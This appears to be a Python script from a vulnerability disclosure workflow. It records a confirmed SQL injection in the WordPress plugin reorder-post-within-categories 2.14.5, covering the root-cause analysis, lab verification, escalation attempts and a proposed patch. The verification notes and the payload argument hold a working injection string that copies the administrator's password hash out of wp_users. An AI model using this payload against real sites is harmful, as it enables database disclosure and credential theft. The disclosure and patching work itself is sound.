"""Record the confirmed reorder-post-within-categories 2.14.5 SQL injection.

Found by the sqli axis added this round (scripts/_vdp_axes_20260804.py): case (3) of the four ways
an injection survives wp_magic_quotes -- the value is interpolated with NO quotes around it, so the
escaping is not bypassed, it is simply irrelevant.  Confirmed dynamically against the local lab.
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.stdout.reconfigure(encoding="utf-8", errors="replace", line_buffering=True)

from rt import kb

RATIONALE = (
    "wp_ajax_user_ordering -> Reorder_Post_Within_Categories_Admin::save_order() verifies "
    "wp_verify_nonce('nonce-UserOrderingChange') and never calls current_user_can(), then passes "
    "$_POST straight to _save_order(), which builds its INSERT by string interpolation with the "
    "values UNQUOTED:  $value[] = \"($post_id, '_rpwc2', $term_id)\"  and, in the other branch, "
    "$values[] = \"({$row->meta_id}, {$order[$idx-$start]}, '_rpwc2', {$term_id})\".  Because there "
    "is no quote around the injected value, wp_magic_quotes' backslashes never come into play - the "
    "payload only has to be quote-free itself.  The nonce is minted by enqueue_scripts(), attached "
    "to 'admin_head-<page>' for the plugin's reorder submenu, which is registered with the "
    "'manage_categories' capability (default: Editor).  So any Editor can read the nonce and reach "
    "the sink.  Verified by scraping the nonce over HTTP with an Editor cookie rather than "
    "computing it, because 'an Editor can obtain this nonce' is the claim under test."
)

VERIFICATION = [
    {"method": "manual-review",
     "detail": "save_order()/shuffle_order()/load_posts()/category_order_change() all verify a "
               "nonce and none calls current_user_can(); the nonce mint is screen-scoped to the "
               "manage_categories submenu."},
    {"method": "dynamic",
     "detail": "Editor (rt_editor, roles=[editor], manage_options=no) GET "
               "/wp-admin/edit.php?page=re-orderPost-post -> HTTP 200, deefuseNounceUserOrdering "
               "present.  POST admin-ajax.php action=user_ordering with "
               "category=<term>), (<post>, 0x72745f73716c695f6d61726b6572, (SELECT user_pass FROM "
               "wp_users WHERE ID=1)) --   -> HTTP 200 and a wp_postmeta row appears holding the "
               "administrator's bcrypt hash ($wp$2y$10$...).  Judged on persisted state, not on "
               "the response body, which is empty by design (wp_die())."},
    {"method": "escalation",
     "detail": "(a) stacked queries REJECTED - appending '; INSERT INTO wp_usermeta ...' left the "
               "attacker's capabilities row unchanged and the role still 'editor'; $wpdb uses "
               "mysqli_query, one statement, so there is NO direct privilege escalation.  "
               "(b) the read IS arbitrary across tables, not just wp_users: a subquery on "
               "wp_options returned admin_email.  (c) shuffle_order (wp_ajax_user_shuffle) is a "
               "SECOND entry point into the same _save_order sink, reproduced with the 4-column "
               "REPLACE INTO tuple - one patch must cover both.  A first attempt at (c) used a "
               "3-column tuple, MySQL rejected the statement, and the run reported 'not "
               "reproduced'; that was a payload bug, not a safe path."},
    {"method": "chain",
     "detail": "Chain conclusion: primitive is arbitrary SELECT smuggled into an INSERT/REPLACE "
               "against wp_postmeta.  It does NOT chain to admin in one step (no stacked queries, "
               "and the INSERT target table is fixed, so wp_usermeta is unreachable).  It DOES "
               "chain to full database disclosure, including every user_pass hash and any secret "
               "another plugin stores in wp_options - the exfiltrated value lands in a postmeta row "
               "the attacker can then read through the plugin's own UI.  Sibling defect found while "
               "chaining: category_order_change() writes $_POST['current_cat'] as an array key into "
               "update_option(RPWC_OPTIONS_2) with no capability check."},
]

vf = kb.VerifiedFinding(
    plugin="reorder-post-within-categories",
    version="2.14.5",
    file="admin/class-reorder-post-within-categories-admin.php",
    line=688,
    vuln_class="sql_injection",
    sink="$wpdb->query",
    code="$value[] = \"($post_id, '_rpwc2', $term_id)\"; $sql = sprintf(\"INSERT INTO {$wpdb->postmeta} "
         "(post_id, meta_key, meta_value) VALUES %s\", implode(',', $value)); $wpdb->query($sql);",
    engines=["engine1", "engine1b", "engine3"],
    agreement=3,
    guards=["nonce:nonce-UserOrderingChange", "capability:NONE"],
    verdict="confirmed",
    confidence=0.95,
    rationale=RATIONALE,
    severity_hint="high",
    diff="- $value[] = \"($post_id, '_rpwc2', $term_id)\";\n"
         "+ $value[] = $wpdb->prepare('(%d, \\'_rpwc2\\', %d)', $post_id, $term_id);\n"
         "  // and add a capability check to save_order()/shuffle_order()/load_posts()/\n"
         "  // category_order_change():\n"
         "+ if ( ! current_user_can( 'manage_categories' ) ) { wp_die( -1, 403 ); }",
    verification=VERIFICATION,
    dynamic={"confirmed": True,
             "escalation_attempted": True,
             "entrypoints": ["wp_ajax_user_ordering", "wp_ajax_user_shuffle"],
             "attacker_role": "editor (manage_categories)",
             "impact": "arbitrary DB read; administrator bcrypt hash exfiltrated to wp_postmeta",
             "not_reached": "stacked queries rejected; no write outside wp_postmeta"},
    source="$_POST['category'] / $_POST['order']",
    rule_id="vdp-axes-2026-08-04/sqli-case3",
)

entry_id = kb.record(vf, {"round": "2026-08-04", "band": "5000-50000", "seed": 731018,
                          "axis": "sqli (unquoted context)"})
print("kb.record ->", entry_id)

status = kb.apply_dynamic(entry_id if isinstance(entry_id, str) else "", {
    "confirmed": True,
    "method": "http",
    "evidence": "admin bcrypt hash written into wp_postmeta via injected subquery, Editor role",
    "escalation_attempted": True,
}, payload="category=<term>), (<post>, 0x72745f73716c695f6d61726b6572, "
           "(SELECT user_pass FROM wp_users WHERE ID=1)) -- ")
print("kb.apply_dynamic ->", status)
